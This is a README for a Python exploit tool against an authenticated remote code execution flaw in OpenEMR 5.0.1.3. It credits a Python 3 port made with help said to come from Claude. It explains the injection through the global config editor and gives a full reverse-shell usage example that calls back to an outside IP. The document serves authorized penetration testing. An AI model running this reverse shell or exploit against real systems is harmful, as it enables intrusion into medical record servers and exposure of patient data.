# OpenEMR 5.0.1.3 - Authenticated Remote Code Execution

> **For educational and authorized penetration testing purposes only.**  
> Do not use against systems you do not have explicit permission to test.

---

## Credits

- **Original Author:** [Cody Zacharias (@Insecurity)](https://insecurity.sh) — [Original Exploit](https://github.com/haccer/exploits/blob/master/OpenEMR-RCE)
- **Updated by:** ChxSec (with assistance from [Claude by Anthropic](https://www.anthropic.com)) — Python 3 compatibility, QoL improvements

---

## Details

| Field        | Info                          |
|--------------|-------------------------------|
| CVE          | N/A (PoC)                     |
| Vendor       | https://www.open-emr.org/     |
| Version      | OpenEMR < 5.0.1 (Patch 4)    |
| Tested On    | Ubuntu LAMP, OpenEMR 5.0.1.3 |
| Type         | Authenticated RCE             |
| Original Date| 2018-08-07                    |

---

## Description

This exploit leverages an authenticated remote code execution vulnerability in OpenEMR versions prior to 5.0.1 Patch 4. An authenticated admin user can inject a command via the global configuration editor (`edit_globals.php`), which is then executed server-side when `daemon_frame.php` is requested.

> **WARNING:** This exploit **will overwrite the OpenEMR global config** with default values. If you do not want this, modify the payload before running.

---

## Requirements

- Python 3
- `requests` library

```bash
pip install requests
```

---

## Usage

```bash
python3 exploit.py <host> -u <user> -p <password> -c <command>
```

### Example — Reverse Shell

```bash
python3 exploit.py http://192.168.1.10/openemr -u admin -p admin -c 'bash -i >& /dev/tcp/192.168.45.167/9001 0>&1'
```

### Arguments

| Argument          | Description                              |
|-------------------|------------------------------------------|
| `host`            | Base URL to OpenEMR install              |
| `-u`, `--user`    | Admin username                           |
| `-p`, `--password`| Admin password                           |
| `-c`, `--cmd`     | Command to execute on the remote host    |

---

## Changes from Original

- Ported to **Python 3** (`base64` encoding fix, reserved word rename)
- Fixed **SyntaxWarnings** from invalid escape sequences in ASCII art (raw strings)
- Prints **banner + example usage** when run with no arguments or `-h`

---

## References

- [Original PoC by Cody Zacharias](https://github.com/haccer/exploits/tree/master/OpenEMR-RCE)
- [Demo Video](https://www.youtube.com/watch?v=DJSQ8Pk_7hc)
- [OpenEMR Source](https://github.com/openemr/openemr/archive/v5_0_1_3.tar.gz)
- [Docker Environment](https://github.com/haccer/exploits/blob/master/OpenEMR-RCE/Dockerfile)

---

## Disclaimer

This tool is provided for **educational purposes and authorized security testing only**. The authors are not responsible for any misuse or damage caused by this tool. Always obtain proper written authorization before testing any system.
